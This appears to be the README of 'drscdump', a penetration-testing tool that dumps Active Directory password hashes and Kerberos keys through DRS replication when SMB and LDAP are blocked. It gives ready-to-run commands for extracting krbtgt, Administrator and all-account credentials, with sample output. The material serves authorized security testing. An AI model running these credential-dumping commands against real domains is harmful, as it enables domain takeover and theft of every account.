# drscdump

drscdump is an experimental take on secretsdump. It recreates some of
secretsdump's functionality using only Kerberos and Windows RPC, and works when
SMB and LDAP are blocked or filtered. Vibe-coded with DeepSeek V4.1 Flash; for
authorized testing only.

## What it does

- Dumps domain password hashes the same way as `secretsdump -just-dc`,
  `-just-dc-user` and `-just-dc-ntlm`.
- Needs only Kerberos (port 88), the Windows RPC endpoint mapper (port 135) and
  the dynamic DRS port that the mapper returns.
- Does not need SMB (445), LDAP (389/636), a copy of NTDS.dit or VSS.
- Reuses secretsdump's parsing and printing code, so the output is the same as
  secretsdump's.

Example:

```console
$ drscdump -k -no-pass -just-dc-user krbtgt -dc-ip 192.0.2.10 \
    'CORP.EXAMPLE/dc01$@dc01.corp.example'
...
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:<nt-hash>:::
[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:<key>
krbtgt:aes128-cts-hmac-sha1-96:<key>
```

You need an account that is allowed to replicate the domain — for example a
domain controller's machine account, a Domain Admin, or an account with
"Replicating Directory Changes (All)". You can log in with a ccache, a password,
an NT hash or an AES key.

## Install

Pick whichever is easiest. All of these install impacket and put the
`drscdump` command on your `PATH`.

```sh
# pipx: isolated, one command
pipx install git+https://github.com/rovnaki/drscdump.git

# uv
uv tool install git+https://github.com/rovnaki/drscdump.git

# pip in a virtualenv
python3 -m venv .venv
. .venv/bin/activate
pip install git+https://github.com/rovnaki/drscdump.git

# or from a downloaded ZIP / local checkout
pip install ./drscdump-main
```

Running `python -m drscdump` also works. The source lives at
<https://github.com/rovnaki/drscdump> (default branch `main`).

## Usage

```sh
# one account, using a ccache
KRB5CCNAME=/path/to/dc.ccache drscdump -k -no-pass -just-dc-user krbtgt \
    -dc-ip 192.0.2.10 'CORP.EXAMPLE/dc01$@dc01.corp.example'

# all accounts, NT hashes only
KRB5CCNAME=/path/to/dc.ccache drscdump -k -no-pass -just-dc -just-dc-ntlm \
    -dc-ip 192.0.2.10 'CORP.EXAMPLE/dc01$@dc01.corp.example'

# password / NT hash / AES key instead of a ccache
drscdump -just-dc-user Administrator -dc-ip 192.0.2.10 \
    'CORP.EXAMPLE/Administrator:Passw0rd!@dc01.corp.example'
drscdump -just-dc-user Administrator -hashes :<nt-hash> -dc-ip 192.0.2.10 \
    'CORP.EXAMPLE/Administrator@dc01.corp.example'
drscdump -just-dc-user Administrator -aesKey <aes256-key> -dc-ip 192.0.2.10 \
    'CORP.EXAMPLE/Administrator@dc01.corp.example'
```

`-k` uses `--ccache PATH` or `$KRB5CCNAME`. `-no-pass` skips the password
prompt. You do not need `kinit` or `klist`.

## Options

`target` (`[domain/]username[@dc-fqdn]`), `-dc-ip`, `-dc-host`, `-domain`,
`-k`, `--ccache`, `-no-pass`, `-hashes`, `-aesKey`, `-password`,
`-just-dc`, `-just-dc-user NAME`, `-just-dc-ntlm`, `-history`, `-outputfile`,
`-debug`, `-ts`, `-timeout` (default 8 seconds), `-retries` (default 3),
`-no-samr`.

SMB, VSS and remote-execution options (`-sam`, `-security`, `-system`, `-ntds`,
`-use-vss`, `-exec`, `-smbexec`, `-wmiexec`, `-ldapfilter`) are not supported:
they print `unsupported: this tool is DRSUAPI-only` and exit with code 2.

For convenience, `-just-dc-user krbtgt` turns on `-history` automatically, so
the previous krbtgt key is included when the domain controller still keeps one.

## How it works

secretsdump normally builds its DRS connection from an SMB session. It uses that
session for three things: the address of the domain controller, its name, and
the login. It never really needed SMB for the DRS work itself.

drscdump skips the SMB session. It takes those three things directly — the
address from `-dc-ip`, the name from the target, and the login from the ccache
or the command line. It then asks the endpoint mapper on port 135 which dynamic
port the DRS service is on, opens a normal RPC connection there, and logs in
with Kerberos using the `host/<dc-fqdn>` ticket. After that it hands over to
impacket's own DRS code, so the rest of the work is unchanged and the output
matches secretsdump.

Only read operations are performed. The tool never writes to Active Directory,
and it never falls back to SMB or LDAP.

`--no-samr` is available for single-user dumps. In that mode drscdump gets the
domain SID from the domain controller's own account instead of from SAMR.

## Tests

```sh
python3 -m venv .venv && . .venv/bin/activate
pip install -e '.[dev]'

# unit tests: no network, no lab required
pytest tests/ -q

# optional live tests against a lab domain controller
DRSCDUMP_LAB=1 \
DRSCDUMP_LAB_DC_IP=192.0.2.10 \
DRSCDUMP_LAB_CCACHE=/path/to/dc.ccache \
DRSCDUMP_LAB_TARGET='CORP.EXAMPLE/dc01$@dc01.corp.example' \
pytest tests/ -q
```

The live tests are skipped unless all four variables are set. One of them
blocks connections to ports 445, 389 and 636, then checks that a normal dump
still succeeds — proof that the tool does not fall back to SMB or LDAP.

## Limitations

- Needs TCP/88 and TCP/135, plus the dynamic DRS port (and SAMR for full dumps).
  If port 135 is filtered there is no way in.
- Does not support NTDS.dit/VSS mode, local SAM/LSA/security hive dumps, or
  remote execution. It only does DRS.
- No RODC support.
- The Kerberos ticket is always requested for `host/<dc-fqdn>`. A ccache from a
  different realm, or an account without replication rights, will fail with a
  clear error.
- `--no-samr` only works with `-just-dc-user`; a full `-just-dc` dump needs SAMR.
- `-just-dc-ntlm` prints NT hashes only, just like secretsdump.
- A domain controller may keep only one password for its krbtgt account. In that
  case no `krbtgt_history*` line is printed. Password history is printed
  whenever the domain controller actually keeps older hashes.

## Credits and license

drscdump builds on impacket 0.13.1 (Apache-2.0, Copyright Fortra, LLC and its
affiliated companies) and reuses its DRS, Kerberos and printing code.

drscdump itself is free software under the MIT license (see [LICENSE](LICENSE)).
It was built as an experiment and vibe-coded with DeepSeek V4.1 Flash. It is
meant for authorized security testing and research only, with no warranty.
